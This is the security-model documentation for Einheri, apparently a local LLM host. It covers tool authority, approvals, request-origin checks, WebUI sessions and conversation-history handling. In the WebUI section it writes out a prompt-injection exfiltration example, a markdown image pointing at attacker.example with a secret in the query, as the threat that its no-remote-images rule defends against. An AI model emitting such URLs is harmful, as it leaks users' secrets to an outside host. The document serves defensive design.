# Security Model

Einheri separates model output from host authority.

The model can suggest text, tool calls, or next actions. Einheri decides whether those
actions are allowed using host policy, workspace boundaries, tool registration, client
grants, and approval records.

Prompt text cannot grant itself new authority.

Tool output cannot grant new authority.

Compatibility endpoints do not bypass authority.

## Authentication

Authentication answers who a client claims to be. It does not automatically grant tools,
workspaces, cloud use, or mutation.

## Authorization

Authorization answers what that authenticated or local caller may do. Unknown authenticated
clients receive zero authority until granted.

## Tools

Tools are registered capabilities. Read-only tools can inspect allowed state. Mutating tools
must pass policy checks and require approval.

## Mutation Approval

Approvals are one-time and precondition-bound. They authorize a specific proposed mutation
while the inspected state still matches.

## MCP

MCP tools imported from local stdio servers remain governed by Einheri. Import does not
grant use, and import does not imply re-export to other clients.

## Cloud Routing

Cloud allowance is independent from tool authority. A request may be allowed to use a cloud
model without being allowed to use tools, and vice versa.

## Workspace Confinement

Workspaces are explicit local roots. Remote clients cannot choose arbitrary local
directories. Prompt content cannot expand workspace boundaries.

## Native API Request Boundary

The native HTTP API validates the `Host` and `Origin` headers of every request and
requires JSON bodies for `POST`, `PUT` and `PATCH`. It applies to every route, including
`/health`, `/ready` and `/metrics`:

- `Host` must be loopback (`127.0.0.1`, `localhost`, `::1`, any port) or listed in
  `EINHERI_API_ALLOWED_HOSTS`.
- `Sec-Fetch-Site: cross-site` is rejected on every route, including top-level
  navigations to the WebUI, unless the request's `Origin` exactly matches an entry in
  `EINHERI_API_ALLOWED_ORIGINS`. Navigations carry no `Origin`, so links to Einheri from
  other websites do not work, by design, even when origins are allowlisted.
- A request with an `Origin` header is rejected unless that origin is listed in
  `EINHERI_API_ALLOWED_ORIGINS`, or it is Einheri's own origin (`http://` plus the
  loopback `Host`) and the request carries a valid WebUI session. The allowlist is empty
  by default.
- A request body sent with `POST`, `PUT` or `PATCH` must be `application/json`. Einheri
  checks this itself rather than relying on the content-type handling of the installed
  FastAPI version.

A request that carries `Origin` or any `Sec-Fetch-*` header is a **browser request**.
Unless its origin is allowlisted, or it is a `Sec-Fetch-Site: same-origin` request
without `Origin` whose `Host` is an allowlisted origin (a reverse proxy), a browser
request needs a valid WebUI session for every method, a valid `X-Einheri-CSRF` header on `POST`, `PUT`, `PATCH` and `DELETE`, a
`Sec-Fetch-Site` other than `same-site`, and must stay inside the WebUI browser scope (see
[WebUI](#webui)). Only `GET /`, `/ui/` (including the one-time login link) and
`/ui/assets/*` are exempt. Opening `/metrics` or `/docs` in a browser tab is
therefore always rejected, while `/health` and `/v1/models` are in the browser scope and
are rejected unless that browser is signed in to the WebUI.

Clients that send neither `Origin` nor `Sec-Fetch-*` headers (the CLI, the Python SDK,
`curl`, server-to-server callers) are unaffected when they address a loopback or allowed
host. The boundary is not authentication for those clients: the native API has none, so
keep `ein serve` bound to loopback and list only host names and origins you control. See
[native API request requirements](../integrations/native-api.md#request-requirements).

The MCP server's HTTP transport applies its own Host, Origin and content-type checks,
configured with `EINHERI_MCP_SERVER_ALLOWED_HOSTS` and
`EINHERI_MCP_SERVER_ALLOWED_ORIGINS`. When bound to loopback, its default allowed origins
name the exact bound port (`http://127.0.0.1:<port>`, `http://localhost:<port>`,
`http://[::1]:<port>`), not any port.

## WebUI

`ein serve` serves a browser chat UI at `/ui/` (`EINHERI_WEBUI_ENABLED`, default on). The
design is in [docs/architecture/webui.md](../architecture/webui.md).

- **Login.** `ein serve` prints a one-time URL, and `ein ui` prints a fresh one for a
  running server. A login token works once, expires after 10 minutes, and is kept only as
  a SHA-256 digest in memory. It is exchanged for an `HttpOnly`, `SameSite=Strict`,
  `Path=/` session cookie, and the browser is redirected so the token leaves the address
  bar. Access logs show the token as `[redacted]`.
- **`ein ui`** reads a per-run secret from `serve-<port>.json` (mode `0600`, in a `0700`
  directory under `$XDG_RUNTIME_DIR/einheri/`, or the data directory's `run/`) and
  presents it to `POST /ui/api/login-token`, which refuses any browser request. A local
  process running as the same user can already call the native API, so the secret does
  not add authority; it keeps session minting out of reach of anything that cannot read
  that file.
- **Sessions** live in memory and end on restart, after 12 hours idle or 7 days, or on
  logout. The CSRF token is per session, held in page memory only, and sent as
  `X-Einheri-CSRF`.
- **Loopback ports share cookies and count as one site.** A page served by another local
  app (`http://127.0.0.1:5173`) receives the Einheri cookie and is "same-site", so
  `SameSite=Strict` does not stop it. The exact-origin check, the `same-site` rejection
  and the CSRF header do.
- **Browser scope.** In this release a session can reach health, readiness, models, its
  own session routes and the basic conversation routes (list, create, read, rename,
  delete one, messages, send, cancel). It cannot set cloud use, a non-local
  execution mode, tools, mutations or knowledge on a turn, and cannot reach tools,
  approvals, workspaces, knowledge, MCP, the OpenAI-compatible routes or delete-all.
- **Untrusted output.** Assistant text is rendered with markdown-it with raw HTML
  disabled, then sanitized with DOMPurify. Links get `rel="noopener noreferrer"`; only
  `http:`, `https:` and `mailto:` links survive.
- **No remote images.** Markdown images are shown as text, never loaded, and the
  Content-Security-Policy allows images only from the UI itself and `data:` URLs. This is
  the defense against prompt-injection exfiltration through image URLs: injected
  instructions can make a model emit `![](https://attacker.example/?q=<secret>)`, and
  loading it would send the secret.
- **Headers.** `/ui/` responses carry a strict Content-Security-Policy (no inline scripts
  or styles, no third-party origins, `frame-ancestors 'none'`),
  `Cross-Origin-Opener-Policy: same-origin`, `Referrer-Policy: no-referrer` and
  `X-Content-Type-Options: nosniff`.
- **Limit: navigation.** The CSP does not restrict top-level navigation. Script running in
  the page, for example through an XSS, could still send data out by navigating the tab
  to another site. That is why the browser scope above is enforced on the server, so an
  XSS can only reach what the scope allows.

## Conversation History

`ein chat` and the `/v1/conversations` API store conversation history locally, on by
default. Set `EINHERI_CONVERSATIONS_ENABLED=false` to turn it off.

- Message text is stored only in the conversation tables of the local database. It never
  goes into telemetry, audit, tool, or approval records. The `storage.log_content` debug
  option does not apply to conversation turns.
- History is untrusted input. Cloud use, sensitivity, tools, and mutations are set per turn
  and are never stored with a conversation. Text in an earlier message cannot approve a
  mutation or enable cloud use.
- When a turn goes to the cloud, the replayed history passes through the same policy
  checks, secret blocking, and redaction as the new message. `ein cloud-preview
  --conversation ID` shows exactly what would be sent.
- Deleting a conversation is a hard delete, and freed database pages are overwritten.
  Backups made before the delete still contain the text.
- The `/v1/conversations` routes sit behind the same
  [native API request boundary](#native-api-request-boundary) as every other route. It
  matters more here because these routes return stored message text. A browser reaches
  them only through a [WebUI](#webui) session.

## Privacy and Redaction

Telemetry avoids prompt text, raw tool output, workspace paths, secrets, and identity
material where those values are not needed for operation. Cloud preview paths redact
sensitive context before any governed cloud call.

For the formal contract, see [trust invariants](trust-invariants.md).
